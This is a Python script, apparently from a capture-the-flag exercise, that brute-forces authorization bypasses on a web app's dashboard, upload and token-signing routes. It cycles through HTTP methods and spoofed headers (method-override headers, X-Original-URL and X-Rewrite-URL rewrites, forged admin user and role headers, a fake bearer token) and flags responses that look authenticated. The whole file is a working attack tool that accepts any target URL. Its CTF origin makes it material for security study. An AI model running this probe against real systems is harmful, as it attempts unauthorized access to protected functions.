#!/usr/bin/env python3
import argparse
import json
import urllib.parse
import urllib.request


def req(base, path, method="GET", headers=None, data=None):
    url = urllib.parse.urljoin(base.rstrip("/") + "/", path)
    body = None
    h = {"User-Agent": "codex-ctf-method-override/1.0"}
    h.update(headers or {})
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        h.setdefault("Content-Type", "application/x-www-form-urlencoded")
    r = urllib.request.Request(url, data=body, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.HTTPRedirectHandler())
    try:
        with opener.open(r, timeout=10) as resp:
            raw = resp.read()
            return {"status": resp.status, "url": resp.geturl(), "headers": dict(resp.headers.items()), "body": raw[:5000].decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {"status": e.code, "url": url, "headers": dict(e.headers.items()), "body": raw[:5000].decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e), "url": url}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_method_override_probe.json")
    args = ap.parse_args()
    probes = []
    paths = ["dashboard", "dashboard/posts", "upload", "sign-token"]
    methods = ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"]
    override_headers = [
        {},
        {"X-HTTP-Method-Override": "GET"},
        {"X-HTTP-Method-Override": "POST"},
        {"X-Method-Override": "GET"},
        {"X-Original-URL": "/dashboard"},
        {"X-Rewrite-URL": "/dashboard"},
        {"X-Forwarded-User": "whale"},
        {"X-User": "whale", "X-Role": "admin"},
        {"Authorization": "Bearer whale"},
    ]
    data = {"title": "probe", "body": "probe", "username": "whale", "role": "admin"}
    for path in paths:
        for method in methods:
            for headers in override_headers:
                # Keep this bounded; OPTIONS/GET with all headers is enough, POST variants matter on post/upload/sign routes.
                if path == "dashboard" and method not in {"GET", "POST", "OPTIONS"}:
                    continue
                if path in {"upload", "sign-token"} and method not in {"GET", "POST", "OPTIONS"}:
                    continue
                res = req(args.base, path, method, headers, data if method in {"POST", "PUT", "PATCH"} else None)
                body = res.get("body", "")
                auth_like = "Realtime" in body or "New Post" in body or "token" in body or "Upload" in body
                rec = {"path": path, "method": method, "headers": headers, "result": res, "auth_like": auth_like}
                probes.append(rec)
                if auth_like or res.get("status") not in {200, 302, 404, 405}:
                    print(method, path, headers, "->", res.get("status", res.get("error")), res.get("url"), "auth_like", auth_like, repr(body[:120]))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "probes": probes}, f, indent=2, sort_keys=True)
    hits = [p for p in probes if p["auth_like"]]
    print("auth_like_hits", len(hits), "total", len(probes))


if __name__ == "__main__":
    main()
